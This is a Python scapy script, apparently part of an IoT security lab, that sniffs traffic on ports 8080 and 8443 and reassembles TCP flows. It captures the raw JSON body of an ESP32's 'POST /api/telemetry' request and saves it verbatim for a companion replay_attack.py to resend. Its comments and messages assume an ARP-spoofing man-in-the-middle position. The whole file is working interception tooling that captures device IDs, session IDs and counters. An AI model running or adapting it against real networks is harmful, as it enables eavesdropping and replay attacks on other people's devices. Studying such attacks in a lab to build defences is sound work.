#!/usr/bin/env python3
import sys
import json
from scapy.all import sniff, Raw, IP, TCP

if len(sys.argv) < 4:
    print("usage: mitm_sniffer.py <iface> <timeout_seconds> <out_json>")
    sys.exit(1)

iface = sys.argv[1]
timeout_seconds = int(sys.argv[2])
out_json = sys.argv[3]

# Dung cho scenario 3: chi can MOT ban tin telemetry hop le gan nhat,
# dung dinh dang object JSON don le, khong phai mang, de replay_attack.py
# doc nguyen van file va gui lam body request.
last_raw_body = None
last_obj = None

# Ghep luong TCP theo tung flow (src_ip, src_port, dst_ip, dst_port),
# vi header + body cua mot request HTTP co the bi chia thanh nhieu goi TCP,
# khien viec tim chuoi "POST /api/telemetry" tren tung goi rieng le bi bo sot.
flows = {}
MAX_BUF = 65536  # gioi han buffer moi flow, tranh phinh to neu khong phai HTTP


def try_extract(buf):
    """
    Thu tach header + body tu buffer da ghep. Tra ve (raw_body, None)
    neu da du du lieu de parse JSON, None neu can doi them goi tiep theo.
    """
    if b"POST /api/telemetry" not in buf:
        return None
    if b"\r\n\r\n" not in buf:
        return None
    header, _, rest = buf.partition(b"\r\n\r\n")

    content_length = None
    for line in header.split(b"\r\n"):
        if line.lower().startswith(b"content-length:"):
            try:
                content_length = int(line.split(b":", 1)[1].strip())
            except ValueError:
                content_length = None
            break

    if content_length is not None:
        if len(rest) < content_length:
            return None  # chua du body, cho goi TCP tiep theo
        raw_body = rest[:content_length]
    else:
        # Khong co Content-Length ro rang, thu parse truc tiep phan con lai.
        raw_body = rest

    try:
        json.loads(raw_body.decode("utf-8"))
    except Exception:
        return None

    return raw_body


def handle(pkt):
    global last_raw_body, last_obj

    if IP not in pkt or TCP not in pkt or Raw not in pkt:
        return

    ip = pkt[IP]
    tcp = pkt[TCP]
    key = (ip.src, tcp.sport, ip.dst, tcp.dport)

    buf = flows.get(key, b"") + bytes(pkt[Raw].load)
    if len(buf) > MAX_BUF:
        buf = buf[-MAX_BUF:]
    flows[key] = buf

    raw_body = try_extract(buf)
    if raw_body is None:
        return

    try:
        obj = json.loads(raw_body.decode("utf-8"))
    except Exception as e:
        print("[-] parse error:", e)
        flows.pop(key, None)
        return

    last_raw_body = raw_body
    last_obj = obj
    flows.pop(key, None)

    print("[+] captured telemetry:", obj.get("device_id"),
          obj.get("session_id"), obj.get("counter"))


sniff(iface=iface, filter="tcp port 8080 or tcp port 8443",
      prn=handle, timeout=timeout_seconds, store=False)

if last_raw_body is not None:
    # Ghi nguyen van byte da bat duoc, khong json.dump lai, de giu dung
    # format va encoding goc ma ESP32 da gui (quan trong cho scenario 3,
    # vi replay_attack.py gui lai nguyen van noi dung file nay).
    with open(out_json, "wb") as f:
        f.write(last_raw_body)
    print("[+] da bat duoc 1 ban tin telemetry hop le")
    print("saved", out_json)
else:
    print("[-] khong bat duoc goi telemetry nao trong thoi gian cho.")
    print("[-] file chua duoc tao. Kiem tra lai ARP spoofing co thanh cong khong,")
    print("[-] va ESP32 co dang gui du lieu trong khoang thoi gian nay khong.")
